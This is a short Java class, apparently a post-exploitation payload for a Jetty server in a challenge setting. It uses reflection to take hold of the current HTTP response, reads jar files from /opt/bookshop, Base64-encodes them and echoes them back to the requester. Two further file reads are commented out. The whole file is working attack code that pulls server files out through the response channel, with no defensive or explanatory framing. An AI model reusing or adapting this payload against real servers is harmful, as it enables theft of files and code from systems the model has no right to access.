import java.nio.file.*;
import java.util.Base64;

public class Pull {
  static void echo(String s) throws Exception {
    Object c = Class.forName("org.eclipse.jetty.server.HttpConnection").getMethod("getCurrentConnection").invoke(null);
    Object r = c.getClass().getMethod("getHttpChannel").invoke(c);
    r = r.getClass().getMethod("getResponse").invoke(r);
    Object out = r.getClass().getMethod("getOutputStream").invoke(r);
    out.getClass().getMethod("write", byte[].class).invoke(out, (Object)s.getBytes());
    out.getClass().getMethod("flush").invoke(out);
  }
  public static void open() throws Exception {
    //byte[] jar_cc = Files.readAllBytes(Paths.get("/opt/bookshop/cc.jar"));
    //byte[] jar_random = Files.readAllBytes(Paths.get("/opt/bookshop/random.jar"));
    byte[] jar_reflect = Files.readAllBytes(Paths.get("/opt/bookshop/reflect.jar"));
    byte[] jar_lobby = Files.readAllBytes(Paths.get("/opt/bookshop/lobby.jar"));
    byte[] jar_rasp = Files.readAllBytes(Paths.get("/opt/bookshop/cc-rasp.jar"));
    //echo(Base64.getEncoder().encodeToString(jar_cc) + "\n");
    //echo(Base64.getEncoder().encodeToString(jar_random) + "\n");
    echo(Base64.getEncoder().encodeToString(jar_reflect) + "\n");
    echo(Base64.getEncoder().encodeToString(jar_lobby) + "\n");
    echo(Base64.getEncoder().encodeToString(jar_rasp) + "\n");
  }
}
